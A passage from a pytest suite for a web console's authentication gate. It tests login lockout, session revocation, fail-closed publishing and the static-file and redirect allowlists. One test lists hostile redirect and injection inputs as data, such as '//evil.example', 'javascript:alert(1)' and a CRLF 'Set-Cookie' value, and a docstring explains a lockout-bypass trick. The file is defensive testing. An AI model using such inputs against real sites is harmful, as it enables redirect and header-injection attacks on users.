            headers={"CF-Connecting-IP": f"203.0.113.{i % 250}"},
        )
    status, _, body = raw(
        address,
        "/api/login",
        "POST",
        {"email": EMAIL, "password": PASSWORD},
        headers={"CF-Connecting-IP": "198.51.100.7"},
    )
    assert status == 429, "a fresh address walked straight past the lockout"
    assert "Locked" in body


def test_signing_in_as_yourself_does_not_buy_more_guesses(gated):
    """A correct password used to reset the *global* counter as well as the client's.

    The reasoning was "a right password says the traffic is not an attack", and it
    only says that about one client. Anybody holding an account could guess seven
    times at other people's passwords, sign in as themselves, and repeat — never
    reaching the per-client limit of eight and resetting the global forty every
    time, so their guessing had no limit at all. A success now forgets that
    client's own failures and nothing else. Scaled down from 8 and 40 so the test
    does not spend a minute hashing.
    """
    address, console = gated
    gate = console.gate
    gate.max_failures, gate.global_max_failures = 4, 10

    guesses = 0
    while guesses < gate.global_max_failures:
        for _ in range(gate.max_failures - 1):  # always one short of the lockout
            if guesses == gate.global_max_failures:
                break
            body = {"email": "someone-else@example.com", "password": f"guess {guesses}"}
            assert raw(address, "/api/login", "POST", body)[0] == 401
            guesses += 1
        if guesses < gate.global_max_failures:
            assert sign_in(address)[0] == 200, "as themselves"

    body = {"email": "someone-else@example.com", "password": "one more"}
    assert raw(address, "/api/login", "POST", body)[0] == 429


def test_an_old_fumble_ages_out_of_the_global_window():
    """What the reset-on-success was standing in for, done properly.

    "One person fumbling twice must not spend everyone's budget" is still the rule
    — it is why a success used to clear the global counter. A window keeps it
    without the hole: failures count towards the global limit for
    `GLOBAL_WINDOW_S` and then stop counting, so the documented rate — forty
    attempts per fifteen minutes — is what the gate actually enforces, and a
    typo on Monday cannot help close the gate on Thursday.
    """
    from tracker.webui.auth import Gate

    now = [0.0]
    gate = Gate(clock=lambda: now[0], max_failures=100, global_max_failures=3, global_window_s=60)
    gate.fail("a")
    gate.fail("b")
    now[0] += 61
    gate.fail("c")
    assert gate.locked_for("anyone") == 0, "two of the three were outside the window"

    gate.fail("d")
    gate.fail("e")
    assert gate.locked_for("anyone") > 0, "three inside it"


def test_a_success_forgets_only_its_own_clients_failures():
    from tracker.webui.auth import Gate

    now = [0.0]
    gate = Gate(clock=lambda: now[0], max_failures=3, global_max_failures=100)
    for client in ("x", "x", "y", "y"):
        gate.fail(client)
    gate.succeed("x")

    assert gate.recent_failures() == 4, "nothing forgotten across the gate"
    gate.fail("y")
    assert gate.locked_for("y") > 0, "y's own count survived x's success"
    assert gate.locked_for("x") == 0


def test_signing_in_works_while_a_command_is_writing(gated, seeded_db):
    """A crawl holds SQLite's write lock for as long as each of its transactions.

    Sign-in wrote `last_seen_at` with the five-second busy timeout and did not catch
    "database is locked", so the right password sat out five seconds and then got
    a 500. The credential check only reads, and WAL readers are never blocked by a
    writer; the stamp is the part that can wait, and it no longer makes the reader
    wait with it.
    """
    import sqlite3
    import time as clock

    address, _ = gated
    holder = sqlite3.connect(seeded_db, timeout=0)
    holder.execute("BEGIN IMMEDIATE")  # what a CLI command's write transaction holds
    try:
        started = clock.monotonic()
        status, cookie = sign_in(address)
        elapsed = clock.monotonic() - started
        assert status == 200, "the right password was refused because a command was writing"
        assert raw(address, "/api/dataset", cookie=cookie)[0] == 200
    finally:
        holder.rollback()
        holder.close()
    assert elapsed < 3, f"the sign-in sat out the busy timeout ({elapsed:.1f}s)"


def test_a_sign_in_still_records_when_it_happened(gated, seeded_db):
    """The stamp is skipped only when the database is busy, not dropped."""
    from tracker import accounts
    from tracker.db import open_db, session_scope

    address, _ = gated
    assert sign_in(address)[0] == 200
    with session_scope(open_db(seeded_db), commit=False) as session:
        assert accounts.by_email(session, EMAIL).last_seen_at is not None


def test_no_accounts_means_no_gate(server):
    """Loopback default: reaching 127.0.0.1 already means having the machine.

    This replaced "no password configured", and the shape of the answer changed
    with it: there is no flag to read, so the server counts rows. `seeded_db` has
    no accounts on it, which is why `server` opens straight in and `gated` — the
    same fixture plus one account — does not.
    """
    address, console = server
    assert console.auth_required is False
    assert request(address, "/api/dataset")[0] == 200

    # The account pages have nothing to do on a console with no accounts, and no
    # link to one can exist, so each goes into the console — and `next` still works.
    for path in ("/signin", "/register", "/forgot", "/reset?t=x", "/confirm?t=x"):
        status, headers, _ = raw(address, path)
        assert status == 303 and headers["Location"] == "/", path
    status, headers, _ = raw(address, "/signin?next=/map")
    assert status == 303 and headers["Location"] == "/map"
    status, _, body = raw(address, "/")
    assert status == 200 and 'window.DC_VIEW=""' in body, "still the console shell"


def test_creating_an_account_closes_the_gate_without_a_restart(server, seeded_db):
    """`tracker users add` runs in another process.

    A flag read at startup would leave a published console open until somebody
    restarted it, which is the trap `Console.auth_required` exists to avoid. The
    staleness window is `AUTH_CACHE_S`, reached past here rather than waited out:
    sleeping five seconds per run to prove a cache exists is a bad trade.
    """
    address, console = server
    assert request(address, "/api/dataset")[0] == 200

    _account(seeded_db)
    console._auth_checked_at = 0.0  # the cache, expired
    assert console.auth_required is True
    assert request(address, "/api/dataset")[0] == 401


def _delete_account(db_path, email=EMAIL):
    """`tracker users rm`, as the CLI does it: another connection, another process."""
    from tracker import accounts
    from tracker.db import open_db, session_scope

    with session_scope(open_db(db_path, readonly=False)) as session:
        assert accounts.delete(session, email), f"no account {email} to delete"


@pytest.mark.parametrize(
    "path",
    [
        "/api/projects",
        "/api/project?id=1",
        "/api/claims?project=1",
        "/api/updates",
        "/api/articles",
        "/api/dataset",
        "/api/health",
        "/static/app.js",
    ],
)
def test_a_deleted_account_stops_reading_on_its_next_request(gated, seeded_db, path):
    """`tracker users rm` runs in another process and cannot reach the gate's table.

    Measured on a copy of production before this was fixed: with the account row
    gone, its session kept getting 200 from `/api/projects`, `/api/project`,
    `/api/claims`, `/api/updates` and `/api/articles` for the rest of its 12-hour
    life. Only `/api/dataset` looked the account up, so only the landing page ever
    noticed. Every route now confirms the session against the row.

    `session_confirm_s` is reached past rather than waited out, for the reason
    `test_creating_an_account_closes_the_gate_without_a_restart` gives.
    """
    address, console = gated
    console.gate.session_confirm_s = 0
    _, cookie = sign_in(address)
    assert raw(address, path, cookie=cookie)[0] == 200, "the fixture must read first"

    _delete_account(seeded_db)
    status, _, _ = raw(address, path, cookie=cookie)
    assert status == 401, f"{path} still served an account that no longer exists"


def test_a_deleted_accounts_session_is_dropped_not_merely_refused(gated, seeded_db):
    """Refusing the request and keeping the token would leave it in the table for
    twelve hours, one database read per request, for nobody."""
    address, console = gated
    console.gate.session_confirm_s = 0
    _, cookie = sign_in(address)
    token = cookie.split("=", 1)[1]
    assert console.gate.session_for(token) is not None

    _delete_account(seeded_db)
    raw(address, "/api/health", cookie=cookie)
    assert console.gate.session_for(token) is None


def test_a_session_does_not_pass_to_whoever_inherits_the_account_id(gated, seeded_db):
    """`account.id` is a plain `INTEGER PRIMARY KEY`, so SQLite hands a deleted id out
    again to the next account created.

    A session that remembered only the id would then sign its holder in as that
    stranger — their watchlist, their name in the header — which is why a session
    also remembers a digest of the credential it was granted against, and a row
    under the same id with a different credential is not the same account.
    """
    address, console = gated
    console.gate.session_confirm_s = 0
    _, cookie = sign_in(address)
    _status, before = as_reader(address, cookie, "/api/dataset")
    old_id = console.gate.session_for(cookie.split("=", 1)[1])
    assert before["account"]["email"] == EMAIL

    _delete_account(seeded_db)
    new_id = _account(seeded_db, "mallory@example.com")
    assert new_id == old_id, "precondition: SQLite reused the id"

    status, after = as_reader(address, cookie, "/api/dataset")
    assert status == 401, f"the old cookie now reads as {after}"


def test_changing_a_password_signs_the_old_session_out(gated, seeded_db):
    """Somebody changes a password because they think it is known.

    A cookie that outlived the change would keep the person who knew it signed in
    for up to twelve hours, and the only way to kill it used to be restarting the
    console for everybody.
    """
    from tracker import accounts
    from tracker.db import open_db, session_scope

    address, console = gated
    console.gate.session_confirm_s = 0
    _, cookie = sign_in(address)
    with session_scope(open_db(seeded_db, readonly=False)) as session:
        accounts.set_password(session, EMAIL, "a different secret")

    assert raw(address, "/api/health", cookie=cookie)[0] == 401
    status, fresh = sign_in(address, "a different secret")
    assert status == 200
    assert raw(address, "/api/health", cookie=fresh)[0] == 200


def test_a_session_is_confirmed_against_its_account_at_most_once_a_window():
    """The database is asked about a session every few seconds, not every request.

    A page load is a dozen static files, all behind the gate. Each one reading the
    account row would be a real cost for an answer that changes about never — so a
    confirmation is good for `session_confirm_s`, and granting a session counts as
    one, because the sign-in has just read the row.
    """
    from tracker.webui.auth import Gate

    now = [100.0]
    gate = Gate(clock=lambda: now[0], session_confirm_s=5)
    asked: list[tuple[int, str]] = []

    def holds(account_id: int, stamp: str) -> bool:
        asked.append((account_id, stamp))
        return True

    token = gate.grant(7, stamp="credential")
    assert gate.session_for(token, confirm=holds) == 7
    assert asked == [], "a sign-in is a confirmation"

    now[0] += 6
    assert gate.session_for(token, confirm=holds) == 7
    assert asked == [(7, "credential")]

    now[0] += 1
    assert gate.session_for(token, confirm=holds) == 7
    assert len(asked) == 1, "inside the window again"


def test_a_session_whose_account_cannot_be_checked_is_refused_but_kept():
    """Three answers, not two.

    `False` — the account is gone or its credential changed — drops the session.
    `None` — the database could not be read just now — refuses *this* request and
    keeps the session, because signing everybody out over a transient read error
    would be a failure of its own.
    """
    from tracker.webui.auth import Gate

    now = [0.0]
    gate = Gate(clock=lambda: now[0], session_confirm_s=0)
    token = gate.grant(3, stamp="s")

    now[0] += 1
    assert gate.session_for(token, confirm=lambda *_: None) is None
    assert gate.session_for(token) == 3, "kept for when the database answers again"

    now[0] += 1
    assert gate.session_for(token, confirm=lambda *_: False) is None
    assert gate.session_for(token) is None, "dropped"


class _Kept:
    """A session store in a dict: what outlives one gate for the next."""

    def __init__(self, *, failing: bool = False):
        self.rows: dict[str, tuple[int, str, float]] = {}
        self.loads = 0
        self.failing = failing

    def save(self, key, account_id, stamp, expires_at):
        if self.failing:
            raise RuntimeError("database is locked")
        self.rows[key] = (account_id, stamp, expires_at)

    def load(self, key):
        self.loads += 1
        return self.rows.get(key)

    def restamp(self, key, stamp):
        account_id, _, expires_at = self.rows[key]
        self.rows[key] = (account_id, stamp, expires_at)

    def delete(self, key):
        self.rows.pop(key, None)


def test_a_session_outlives_the_gate_that_granted_it_and_is_checked_first():
    """Every deploy restarts the console: eleven on the night of 2026-11-09, each one
    signing every reader out. A new gate on the same store restores the session, and
    reads the account once before it opens anything."""
    from tracker.webui.auth import Gate, token_key

    kept = _Kept()
    wall = [1_000_000.0]
    first = Gate(clock=lambda: 50.0, store=kept, wall=lambda: wall[0])
    token = first.grant(7, stamp="credential")
    assert token not in str(kept.rows) and token_key(token) in kept.rows, "only the hash"

    asked: list[int] = []
    after = Gate(clock=lambda: 3.0, store=kept, wall=lambda: wall[0])
    assert after.session_for(token, confirm=lambda a, s: asked.append(a) or True) == 7
    assert asked == [7], "restored sessions are confirmed before they open anything"

    gone = Gate(clock=lambda: 3.0, store=kept, wall=lambda: wall[0])
    assert gone.session_for(token, confirm=lambda *_: False) is None
    assert kept.rows == {}, "an account that no longer holds drops the kept row too"


def test_a_signed_out_or_expired_session_is_not_restored():
    from tracker.webui.auth import SESSION_TTL_S, Gate

    kept = _Kept()
    wall = [1_000_000.0]
    gate = Gate(store=kept, wall=lambda: wall[0])
    out = gate.grant(1, stamp="s")
    old = gate.grant(2, stamp="s")
    gate.revoke(out)

    wall[0] += SESSION_TTL_S + 1
    after = Gate(store=kept, wall=lambda: wall[0])
    assert after.session_for(out, confirm=lambda *_: True) is None
    assert after.session_for(old, confirm=lambda *_: True) is None
    assert kept.rows == {}


def test_an_unknown_cookie_is_asked_of_the_store_once_a_minute_not_every_request():
    from tracker.webui.auth import UNKNOWN_FOR_S, Gate

    kept = _Kept()
    now = [0.0]
    gate = Gate(clock=lambda: now[0], store=kept)
    for _ in range(20):
        assert gate.session_for("a" * 43) is None
    assert kept.loads == 1
    now[0] += UNKNOWN_FOR_S + 1
    gate.session_for("a" * 43)
    assert kept.loads == 2


def test_a_store_that_cannot_write_costs_only_the_restart():
    from tracker.webui.auth import Gate

    gate = Gate(store=_Kept(failing=True))
    token = gate.grant(4, stamp="s")
    assert gate.session_for(token) == 4


def test_a_restarted_console_keeps_its_readers_signed_in(seeded_db):
    """End to end, on the database: sign in, start a new console on the same file —
    what a deploy does — and the cookie still opens the console. Signing out, or a
    password changed while it was down, does not survive the restart."""
    from http.server import ThreadingHTTPServer

    from tracker import accounts
    from tracker.db import open_db, session_scope

    _account(seeded_db)

    def start():
        console = Console(seeded_db)
        handler = type("Bound", (Handler,), {"console": console})
        httpd = ThreadingHTTPServer(("127.0.0.1", 0), handler)
        httpd.daemon_threads = True
        threading.Thread(target=httpd.serve_forever, kwargs=FAST_POLL, daemon=True).start()
        return httpd, console

    def stop(httpd, console):
        httpd.shutdown()
        httpd.server_close()
        console.close()

    httpd, console = start()
    _, kept = sign_in(httpd.server_address)
    _, leaving = sign_in(httpd.server_address)
    assert raw(httpd.server_address, "/api/logout", "POST", {}, cookie=leaving)[0] == 200
    stop(httpd, console)

    httpd, console = start()
    try:
        assert raw(httpd.server_address, "/api/health", cookie=kept)[0] == 200
        assert raw(httpd.server_address, "/api/health", cookie=leaving)[0] == 401
    finally:
        stop(httpd, console)

    with session_scope(open_db(seeded_db, readonly=False)) as session:
        accounts.set_password(session, EMAIL, "a new secret here")
    httpd, console = start()
    try:
        assert raw(httpd.server_address, "/api/health", cookie=kept)[0] == 401
    finally:
        stop(httpd, console)


@pytest.fixture
def published(seeded_db):
    """A console started the way `tracker cloudflare` starts it: behind a tunnel."""
    from http.server import ThreadingHTTPServer

    _account(seeded_db)
    console = Console(seeded_db, published=True)
    handler = type("Bound", (Handler,), {"console": console})
    httpd = ThreadingHTTPServer(("127.0.0.1", 0), handler)
    httpd.daemon_threads = True
    threading.Thread(target=httpd.serve_forever, daemon=True).start()
    try:
        yield httpd.server_address, console
    finally:
        httpd.shutdown()
        httpd.server_close()
        console.close()


def test_a_published_console_fails_closed_when_its_last_account_goes(published, seeded_db):
    """Publishing with no accounts was refused at startup and nowhere after it.

    Whether a sign-in is needed is re-read from "does any account exist" every
    few seconds, so `tracker users rm` of the last account turned a tunnelled
    console into an open one — the whole dataset on a public URL — and the CLI
    said so as if it were good news ("open again"). A published console now
    requires a sign-in whatever the account count, so with none left it refuses
    everyone and says why on the sign-in form. The public pages stay what they are
    for everybody else: a stranger is still shown the front page, not the console.
    """
    address, console = published
    console.gate.session_confirm_s = 0
    _, cookie = sign_in(address)
    assert raw(address, "/api/dataset", cookie=cookie)[0] == 200

    _delete_account(seeded_db)
    console._auth_checked_at = 0.0  # the cache, expired
    assert console.auth_required is True, "a tunnel is not loopback, whatever the count"
    for path in ("/api/dataset", "/api/projects", "/api/health", "/static/app.js"):
        assert raw(address, path)[0] == 401, f"{path} was served on a published console"
        assert raw(address, path, cookie=cookie)[0] == 401, f"{path}: the old session too"
    status, _, body = raw(address, "/")
    assert status == 200 and 'href="/signin"' in body, "the front page, and not the console"
    assert raw(address, "/signin")[0] == 200
    status, headers, _ = raw(address, "/updates")
    assert status == 303 and headers["Location"] == "/signin?next=/updates"
    assert raw(address, "/static/public/site.css")[0] == 200

    status, _, body = raw(address, "/api/login", "POST", {"email": EMAIL, "password": PASSWORD})
    assert status == 503
    assert "tracker users add" in body, "the refusal says what fixes it"


def test_a_loopback_console_still_opens_when_its_last_account_goes(gated, seeded_db):
    """The other half of the split, unchanged: on loopback, zero accounts is the
    no-setup default a fresh install has, because reaching 127.0.0.1 already means
    having the machine."""
    address, console = gated
    _delete_account(seeded_db)
    console._auth_checked_at = 0.0
    assert console.auth_required is False
    assert raw(address, "/api/dataset")[0] == 200


def test_publishing_tells_the_console_it_is_published(seeded_db, monkeypatch):
    """The flag has to reach the server from both ways of publishing, or the
    fail-closed rule protects nothing."""
    from typer.testing import CliRunner

    from tracker.cli import app

    class FakeTunnel:
        via_proxy, url, confirmed, kind = None, "https://console.example", True, "quick"

        def stop(self) -> None:
            pass

    _account(seeded_db)
    started: list[dict] = []
    monkeypatch.setattr("tracker.webui.server.serve", lambda path, **kw: started.append(kw))
    monkeypatch.setattr("tracker.webui.tunnel.find_cloudflared", lambda: "cloudflared")
    monkeypatch.setattr("tracker.webui.tunnel.quick_tunnel", lambda *a, **kw: FakeTunnel())
    runner = CliRunner()

    for argv in (["cloudflare", "--quick"], ["serve", "--tunnel", "--no-open"]):
        result = runner.invoke(app, ["--db", str(seeded_db), *argv])
        assert result.exit_code == 0, result.output
    assert [kw["published"] for kw in started] == [True, True]

    started.clear()
    assert runner.invoke(app, ["--db", str(seeded_db), "serve", "--no-open"]).exit_code == 0
    assert started[0]["published"] is False

    # A network address that started gated keeps its gate too: the same trap as a
    # tunnel, reached by `--allow-remote` instead.
    started.clear()
    argv = ["serve", "--no-open", "--host", "0.0.0.0", "--allow-remote"]
    assert runner.invoke(app, ["--db", str(seeded_db), *argv]).exit_code == 0
    assert started[0]["published"] is True


def test_deleting_the_last_account_says_what_it_does_to_a_published_console(seeded_db):
    """It used to announce "the console is open again", which on the host — the
    only place a console is published — was the one outcome that must not happen."""
    from typer.testing import CliRunner

    from tracker.cli import app

    _account(seeded_db)
    runner = CliRunner()

    def said(result) -> str:
        return " ".join(result.output.split())  # Rich wraps at the runner's width

    declined = runner.invoke(app, ["--db", str(seeded_db), "users", "rm", EMAIL], input="n\n")
    assert "last account" in said(declined), "the prompt says so before anything goes"
    assert declined.exit_code != 0

    removed = runner.invoke(app, ["--db", str(seeded_db), "users", "rm", EMAIL, "--yes"])
    assert removed.exit_code == 0, removed.output
    assert "refuses every sign-in" in said(removed)
    assert "open again" not in said(removed)


# --- the public surface ------------------------------------------------------------
#
# Before signing in, a browser may have the seven public pages at their own routes
# and the five files in `assets.PUBLIC_STATIC`, and nothing else. A signed-out link to
# a console page comes back to that page after signing in, and `next` can never send
# anybody off the site.

#: Every path a stranger is redirected from, and one a signed-in reader is. The
#: cache, length and keep-alive tests run over all of them.
ANONYMOUS_REDIRECTS = (
    "/updates",
    "/admin/",
    "/projects/42",
    "/login",
    "/signup",
    "/reset",
    "/confirm",
    "/signin?next=//evil.example",
)
SIGNED_IN_REDIRECTS = ("/signin", "/signin?next=/map", "/register", "/forgot", "/login", "/signup")


def _fetch(address, path, method="GET", cookie=None):
    """`raw` for any file: the body stays bytes, so a font is not decoded as text."""
    conn = HTTPConnection(*address, timeout=30)
    conn.request(method, path, headers={"Cookie": cookie} if cookie else {})
    response = conn.getresponse()
    body = response.read()
    conn.close()
    return response.status, dict(response.getheaders()), body


def _redirects_to(address, path, cookie=None) -> str:
    """Where the 303 that `path` must answer points."""
    status, headers, body = raw(address, path, cookie=cookie)
    assert status == 303, f"{path}: {status}"
    assert body == "", f"{path}: a redirect carries no body"
    return headers["Location"]


def test_safe_next_accepts_only_the_consoles_own_pages():
    """`next` is an allowlist of whole paths, so no spelling a browser would read as
    another host, a script or some other page can survive it."""
    from tracker.webui.server import safe_next

    for good in ("/", "/updates", "/admin", "/projects/42"):
        assert safe_next(good) == good
    assert safe_next("/projects/0042") == "/projects/42", "canonical: one page, one URL"

    for bad in (
        None,
        "",
        123,
        ["/"],
        # Another host, however it is spelled.
        "//evil.example",
        "/\\evil.example",
        "\\\\evil",
        "https://evil.example/updates",
        "javascript:alert(1)",
        # A path with something riding on it.
        "/updates?x=1",
        "/updates#x",
        "/%2F%2Fevil.example",
        "/\t/evil.example",
        "/updates\r\nSet-Cookie: x",
        # Near misses, which are not normalised into a hit.
        " /updates",
        "/updates/",
        "/projects/42/",
        "/projects/-1",
        "/projects/٤٢",  # Arabic-Indic 42: `\d` matches it and int() reads it
        "/projects/" + "9" * 19,
        "/" + "a" * 9_999,
        # Pages that are not the console, or not pages.
        "/signin",
        "/register",
        "/login",
        "/api/dataset",
        "/static/app.js",
    ):
        assert safe_next(bad) is None, repr(bad)


def test_a_signed_out_deep_link_comes_back_after_signing_in(gated):
    """The morning email, the admin's "a sign-up is waiting" link and a tab whose
    session died in a deploy all used to land on Updates after signing in."""
    address, _ = gated
    assert _redirects_to(address, "/projects/42") == "/signin?next=/projects/42"
    assert _redirects_to(address, "/admin/") == "/signin?next=/admin"

    credentials = {"email": EMAIL, "password": PASSWORD, "next": "/projects/42"}
    status, headers, body = raw(address, "/api/login", "POST", credentials)
    assert status == 200 and json.loads(body)["next"] == "/projects/42"
    cookie = headers["Set-Cookie"].split(";")[0]
    status, _, page = raw(address, "/projects/42", cookie=cookie)
    assert status == 200 and "window.DC_PROJECT=42" in page


def test_a_redirect_says_nothing_about_whether_a_project_exists(gated, seeded_db):
    """Decided by the path alone, so a stranger cannot walk the ids to count them."""
    from sqlalchemy import select

    from tracker.db import open_db, session_scope
    from tracker.models import Project

    with session_scope(open_db(seeded_db), commit=False) as session:
        real = session.scalar(select(Project.id))
    assert real is not None

    address, _ = gated
    answers = []
    for project in (real, 999_999_999):
        status, headers, body = raw(address, f"/projects/{project}")
        location = headers.get("Location", "").replace(str(project), "<id>")
        answers.append((status, location, headers.get("Content-Length"), body))
    assert answers[0] == answers[1]
    assert answers[0][:2] == (303, "/signin?next=/projects/<id>")


def test_a_sign_in_will_not_send_you_off_the_site(gated):
    address, _ = gated
    for evil in ("//evil.example", "https://evil.example/"):
        credentials = {"email": EMAIL, "password": PASSWORD, "next": evil}
        status, _, body = raw(address, "/api/login", "POST", credentials)
        assert status == 200 and json.loads(body)["next"] == "/", evil

    # A crafted link visibly loses its payload rather than carrying it into the form.
    assert _redirects_to(address, "/signin?next=//evil.example") == "/signin"
    _, cookie = sign_in(address)
    assert _redirects_to(address, "/signin?next=//evil.example", cookie=cookie) == "/"


def test_signed_in_readers_skip_the_forms(gated):
    address, _ = gated
    _, cookie = sign_in(address)
    for path, where in (
        ("/signin", "/"),
        ("/signin?next=/map", "/map"),
        ("/register", "/"),
        ("/forgot", "/account"),
    ):
        assert _redirects_to(address, path, cookie=cookie) == where, path

    # The old names go to the new ones, signed in or not, without their query.
    for who in (None, cookie):
        assert _redirects_to(address, "/login", cookie=who) == "/signin"
        assert _redirects_to(address, "/signup", cookie=who) == "/register"
        assert _redirects_to(address, "/login?next=/map", cookie=who) == "/signin"


def test_a_public_page_is_fixed_bytes(gated):
    """Nothing from the request reaches a public page, so a crafted link cannot put
    anything on one."""
    address, _ = gated
    status, _, to_map = raw(address, "/signin?next=/map")
    assert status == 200
    status, _, to_capex = raw(address, "/signin?next=/capex")
    assert status == 200
    assert to_map == to_capex
    assert "/map" not in to_map and "/capex" not in to_capex


@pytest.mark.parametrize("path", PUBLIC_DOCUMENTS)
def test_the_public_pages_run_no_inline_script(gated, path):
    """Under `PUBLIC_CSP` an inline script would not run, so a page that had one
    would be a dead form — and an injected one would not run either.

    `method="post"` on every form is for the browser with scripts off: a form
    without it submits as a GET, with the password in the address bar.
    """
    from tracker.webui.server import PUBLIC_CSP

    address, _ = gated
    _, headers, body = raw(address, path)
    for tag in re.findall(r"<script\b[^>]*>", body):
        assert "src=" in tag, f"{path}: an inline script, {tag}"
    handler = re.search(r"\son[a-z]+=", body)
    assert handler is None, f"{path}: an inline event handler, {handler and handler[0]}"
    for form in re.findall(r"<form\b[^>]*>", body):
        assert 'method="post"' in form, f"{path}: {form}"

    csp = headers["Content-Security-Policy"]
    assert csp == PUBLIC_CSP
    (scripts,) = [d.strip() for d in csp.split(";") if d.strip().startswith("script-src")]
    assert scripts == "script-src 'self'" and "unsafe-inline" not in scripts
    assert "frame-ancestors 'none'" in csp
    cache = headers["Cache-Control"]
    assert "no-store" in cache and "no-transform" in cache


def test_everything_a_public_page_asks_for_is_public(gated):
    """A reference a stranger cannot fetch is a page that renders without its fonts or
    its form script, for exactly the visitor it was written for."""
    address, _ = gated
    served = [raw(address, path)[2] for path in PUBLIC_DOCUMENTS]
    served.append(raw(address, "/static/public/site.css")[2])
    served.append(raw(address, "/static/docs/docs.css")[2])
    served.append(raw(address, "/static/pages/pages.css")[2])

    asked: set[str] = set()
    for text in served:
        for reference in re.findall(r"/static/[^\s\"'()<>]+", text):
            path, _, query = reference.partition("?")
            assert query.startswith("v="), f"{reference} is not stamped with its version"
            relative = path[len("/static/") :]
            assert relative in assets.PUBLIC_STATIC, f"{reference} would 401 for a stranger"
            asked.add(relative)
    assert asked == set(assets.PUBLIC_STATIC), "an allowlisted file that nothing asks for"
    for relative in assets.PUBLIC_STATIC:
        assert _fetch(address, f"/static/{relative}")[0] == 200, relative

    pages = {
        *assets.PUBLIC_PAGES.values(),
        assets.NOT_FOUND_PAGE,
        assets.DOCS_SHELL,
        assets.STATUS_SHELL,
    }
    on_disk = {
        path.relative_to(assets.STATIC_ROOT).as_posix()
        for path in assets.PUBLIC_ROOT.rglob("*")
        if path.is_file()
    }
    listed = {name for name in assets.PUBLIC_STATIC if name.startswith("public/")}
    assert on_disk == listed | {f"public/{page}" for page in pages}, "a stray public file"
    assert not [name for name in assets.PUBLIC_STATIC if name.endswith(".html")]


def test_the_anonymous_surface_is_exactly_the_allowlist(gated):
    """Every file under `static/`, not a hand-picked few: a file added to the tree
    later is private until somebody lists it."""
    from urllib.parse import quote

    address, _ = gated
    files = sorted(
        path.relative_to(assets.STATIC_ROOT).as_posix()
        for path in assets.STATIC_ROOT.rglob("*")
        if path.is_file()
    )
    assert set(assets.PUBLIC_STATIC) <= set(files)
    for relative in files:
        status = _fetch(address, "/static/" + quote(relative))[0]
        assert status == (200 if relative in assets.PUBLIC_STATIC else 401), relative
    # The filesystems both machines have fold case, and `%2e` is a dot to one; the
    # allowlist is compared as sent, so neither reaches a real file.
    for relative in assets.PUBLIC_STATIC:
        for variant in (relative.upper(), relative.replace(".", "%2e", 1)):
            assert _fetch(address, "/static/" + variant)[0] == 401, variant


def test_a_public_stylesheet_cannot_pull_in_a_private_one(gated, tmp_path, monkeypatch, caplog):
    """A stylesheet is served with its `@import`s folded in, so a public one that
    imported a gated layer would hand that layer to anybody. It is refused loudly."""
    import logging

    real = assets.PUBLIC_ROOT / "site.css"
    assert assets.css_parts(real) == [real], "the real one is one file"

    root = tmp_path / "static"
    (root / "public").mkdir(parents=True)
    (root / "public" / "site.css").write_text(
        '@import url("../private.css");\n.open-rule{color:red}\n', encoding="utf-8"
    )
    (root / "private.css").write_text(".gated-rule{color:blue}\n", encoding="utf-8")
    monkeypatch.setattr(assets, "STATIC_ROOT", root)
    monkeypatch.setattr(assets, "PUBLIC_STATIC", frozenset({"public/site.css"}))

    address, _ = gated
    with caplog.at_level(logging.ERROR):
        status, _, body = raw(address, "/static/public/site.css")
    assert status == 500
    assert "gated-rule" not in body and "open-rule" not in body
    assert "private.css" in caplog.text, "and the log names the file"


def test_a_font_inside_a_stylesheet_is_versioned(gated, tmp_path, monkeypatch):
    """Fonts named inside a stylesheet were fetched at bare URLs answered `no-cache`,
    so every page load downloaded them again."""
    root = tmp_path / "static"
    (root / "public").mkdir(parents=True)
    (root / "fonts").mkdir()
    font = root / "fonts" / "face.woff2"
    font.write_bytes(b"wOF2 stand-in")
    sheet = root / "public" / "site.css"
    sheet.write_text(
        '@font-face{font-family:F;src:url("../fonts/face.woff2") format("woff2")}\n',
        encoding="utf-8",
    )
    monkeypatch.setattr(assets, "STATIC_ROOT", root)
    monkeypatch.setattr(assets, "PUBLIC_STATIC", frozenset({"public/site.css", "fonts/face.woff2"}))

    token = assets.version_token(font)
    assert f'url("/static/fonts/face.woff2?v={token}")' in assets.bundle_css(sheet)

    # The served stylesheet carries the font's token, so its own must move with it.
    before = assets.version_token(sheet)
    stat = font.stat()
    os.utime(font, ns=(stat.st_atime_ns, stat.st_mtime_ns + 1_000_000_000))
    touched = assets.version_token(sheet)
    assert touched != before, "a replaced font kept the stylesheet's URL"
    sheet.write_text(sheet.read_text(encoding="utf-8") + ".x{}\n", encoding="utf-8")
    assert assets.version_token(sheet) != touched

    # One bad path must not turn the token into "0", which a request asking with
    # "0" would then match and be told to cache for a year.
    broken = root / "public" / "broken.css"
    broken.write_text(
        '@font-face{src:url("../fonts/face.woff2")}\n@font-face{src:url("../fonts/gone.woff2")}\n',
        encoding="utf-8",
    )
    assert assets.version_token(broken) != "0"

    address, _ = gated
    status, headers, _ = _fetch(address, f"/static/public/site.css?v={assets.version_token(sheet)}")
    assert status == 200 and "immutable" in headers["Cache-Control"]


def test_a_same_document_reference_in_css_is_left_alone(tmp_path, monkeypatch):
    """`url(#hatch)` names an element of the page. Rewritten, it became a URL under
    `/static/` that no file answers."""
    root = tmp_path / "static"
    root.mkdir()
    font = root / "a.woff2"
    font.write_bytes(b"font")
    sheet = root / "s.css"
    sheet.write_text(
        '.plan .hatch{fill: url(#hatch)}\n@font-face{src:url("a.woff2?x=1#y")}\n', encoding="utf-8"
    )
    monkeypatch.setattr(assets, "STATIC_ROOT", root)

    bundled = assets.bundle_css(sheet)
    assert "fill: url(#hatch)" in bundled
    assert f'url("/static/a.woff2?v={assets.version_token(font)}#y")' in bundled
    assert "x=1" not in bundled, "the source's own query is replaced by the token"


def test_the_front_page_is_never_cached_and_varies_by_cookie(gated):
    """`/` is two documents, the front page and the console, chosen by the cookie."""
    address, _ = gated
    _, cookie = sign_in(address)
    for who in (None, cookie):
        status, headers, _ = raw(address, "/", cookie=who)
        assert status == 200
        assert "no-store" in headers["Cache-Control"] and headers.get("Vary") == "Cookie"

    for path, who in [(p, None) for p in ANONYMOUS_REDIRECTS] + [
        (p, cookie) for p in SIGNED_IN_REDIRECTS
    ]:
        status, headers, _ = raw(address, path, cookie=who)
        assert status == 303 and "no-store" in headers["Cache-Control"], path


def test_a_forged_or_revoked_cookie_gets_the_front_page(gated):
    from tracker.webui.auth import COOKIE

    address, _ = gated
    _, revoked = sign_in(address)
    assert raw(address, "/api/logout", "POST", {}, cookie=revoked)[0] == 200
